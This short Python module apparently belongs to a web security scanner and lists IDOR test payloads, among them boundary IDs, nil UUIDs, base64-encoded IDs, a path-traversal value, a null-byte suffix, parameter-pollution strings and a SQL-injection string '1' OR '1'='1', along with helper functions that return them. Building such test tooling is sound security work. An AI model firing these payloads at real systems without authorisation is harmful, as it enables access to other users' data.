"""IDOR Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "numeric": ["1", "2", "0", "-1", "99999", "2147483647", "1' OR '1'='1"],
    "uuid": [
        "00000000-0000-0000-0000-000000000000",
        "ffffffff-ffff-ffff-ffff-ffffffffffff",
    ],
    "encoded": ["MQ==", "Mg==", "../1", "1%00"],
    "pollution": ["id=1&id=2", "user_id=1&user_id=admin"],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
